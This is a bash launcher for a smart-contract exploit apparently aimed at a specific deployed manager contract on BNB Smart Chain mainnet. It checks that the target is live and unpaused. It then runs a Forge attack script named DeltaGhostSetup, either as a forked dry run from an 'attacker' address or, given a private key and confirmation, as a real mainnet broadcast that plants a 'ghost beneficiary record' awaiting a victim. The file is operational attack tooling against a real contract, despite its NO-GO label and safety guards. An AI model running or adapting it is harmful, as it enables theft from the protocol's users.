#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"

# EX-34 Delta M-01 ghost-position record — NO-GO package.
# Default action is a read-only-for-state fork simulation on BSC (no broadcast).
# The exploit is victim-gated; broadcasting setup alone spends gas for zero return.

: "${RPC_URL:=https://bsc-rpc.publicnode.com}"
export RPC_URL

MGR="0xc774edbEaf3e190b8fE9B9EBC753b58408949430"
EXPECTED_CHAIN_ID="56"

echo "[preflight] RPC chain id check"
CHAIN_ID=$(cast chain-id --rpc-url "$RPC_URL")
if [[ "$CHAIN_ID" != "$EXPECTED_CHAIN_ID" ]]; then
  echo "ABORT: chain id $CHAIN_ID != $EXPECTED_CHAIN_ID (expected BSC)" >&2
  exit 1
fi

echo "[preflight] manager code + openPaused"
CODE=$(cast code "$MGR" --rpc-url "$RPC_URL")
if [[ "$CODE" == "0x" || -z "$CODE" ]]; then
  echo "ABORT: no code at manager $MGR" >&2
  exit 1
fi
PAUSED=$(cast call "$MGR" "openPaused()(bool)" --rpc-url "$RPC_URL")
if [[ "$PAUSED" != "false" ]]; then
  echo "ABORT: manager openPaused=$PAUSED (expected false)" >&2
  exit 1
fi
echo "[preflight] OK chain_id=$CHAIN_ID manager_code_bytes=$(( (${#CODE}-2)/2 )) openPaused=$PAUSED"

SCRIPT="script/DeltaGhostSetup.s.sol:DeltaGhostSetup"

if [[ "${1:-}" == "--broadcast" ]]; then
  echo "[guard] --broadcast requested"
  if [[ "${CONFIRM_BROADCAST:-}" != "YES" ]]; then
    echo "ABORT: set CONFIRM_BROADCAST=YES to broadcast (NO-GO: victim interaction still required)" >&2
    exit 1
  fi
  if [[ -z "${PRIVATE_KEY:-}" ]]; then
    echo "ABORT: PRIVATE_KEY env is not set" >&2
    exit 1
  fi
  export DRY_RUN=0
  echo "[broadcast] WARNING: creates ghost beneficiary record only; no victim = no profit. Broadcasting only with explicit confirmation."
  forge script "$SCRIPT" --rpc-url "$RPC_URL" --broadcast --chain "$EXPECTED_CHAIN_ID" -vvv
else
  : "${FORK_BLOCK:=140736546}"
  : "${ATTACKER_ADDRESS:=0x000000000000000000000000000000000000a11c}"
  export DRY_RUN=1
  export ATTACKER_ADDRESS
  echo "[dry-run] fork block=$FORK_BLOCK attacker=$ATTACKER_ADDRESS (no broadcast)"
  forge script "$SCRIPT" --rpc-url "$RPC_URL" --fork-block-number "$FORK_BLOCK" --sender "$ATTACKER_ADDRESS" -vvvv
fi
